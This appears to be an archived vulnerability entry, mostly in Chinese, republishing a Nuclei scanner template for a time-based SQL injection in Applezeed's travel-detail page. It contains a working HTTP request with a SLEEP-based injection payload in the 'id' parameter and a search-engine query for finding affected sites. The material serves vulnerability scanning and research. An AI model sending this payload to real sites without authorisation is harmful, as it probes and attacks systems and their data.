---
title: 'applezeed-sqli: Applezeed - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Applezeed
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/applezeed-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Bo4XSRwecfD5MQd8k12oGZh7hPkXoB7iD2cFtifwZuN42dvJQSqm7kJ5SP9Cy_dIXkiBTdJj_LxI0Q
references:
- https://www.scribd.com/document/750003702/nykaa
- https://cxsecurity.com/author/Baku+Hantam+Crew/1/
- https://projectdiscovery.io/blog/hacking-apple-with-sql-injection
- https://github.com/projectdiscovery/nuclei-templates
---

# applezeed-sqli: Applezeed - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bo4XSRwecfD5MQd8k12oGZh7hPkXoB7iD2cFtifwZuN42dvJQSqm7kJ5SP9Cy_dIXkiBTdJj_LxI0Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Applezeed
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Applezeed's 'travel-details.php?id=' URL with possible time-based SQL injection (SQLi) vulnerability allows attackers to manipulate the 'id' parameter, potentially causing delays in SQL queries and unauthorized retrieval of travel information from the database

## PoC

```yaml
id: applezeed-sqli

info:
  name: Applezeed - SQL Injection
  author: r3Y3r53
  severity: high
  description: |
    Applezeed's 'travel-details.php?id=' URL with possible time-based SQL injection (SQLi) vulnerability allows attackers to manipulate the 'id' parameter, potentially causing delays in SQL queries and unauthorized retrieval of travel information from the database
  reference:
    - https://cxsecurity.com/issue/WLB-2019120057
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    google-query: intext:"Power BY applezeed.com"
  tags: time-based-sqli,sqli,unauth,applezeed,vuln

http:
  - raw:
      - |
        @timeout: 15s
        GET /travel-detail.php?id=1%27AND%20(SELECT%20*%20FROM%20(SELECT(SLEEP(6)))bAKL)%20AND%20%27vRxe%27=%27vRxe HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "applezeed")'
          - 'status_code == 200'
        condition: and
# digest: 490a00463044022021b622ea18c0244e5fa7432e37d0d386e52df277847ae871006b6ad648ce8b440220630d4b32570474a02babac4a0cb2f76fb3798550985323cdff66f8356f7e6e74:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_applezeed-sqli-applezeed-sql-injection.yaml`](../../pocs/2025/2025_applezeed-sqli-applezeed-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/applezeed-sqli.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://cxsecurity.com/author/Baku+Hantam+Crew/1/
- https://projectdiscovery.io/blog/hacking-apple-with-sql-injection
- https://github.com/projectdiscovery/nuclei-templates
